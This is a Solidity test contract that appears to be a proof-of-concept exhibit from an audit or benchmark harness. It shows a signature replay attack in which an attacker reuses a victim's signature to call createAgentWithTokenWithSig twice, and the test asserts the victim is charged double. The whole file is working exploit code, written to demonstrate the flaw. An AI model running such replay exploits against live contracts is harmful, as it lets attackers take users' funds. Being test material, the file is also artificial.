// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_102_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory server = "server";
        (bytes memory sig, ) = generateSignature(pid, proposal, server);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), server, address(mockToken), sig);

        bool secondOk;
        vm.prank(attacker);
        try blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), server, address(mockToken), sig) {
            secondOk = true;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "signature replay did not succeed");

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 200e18, "victim not charged twice");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
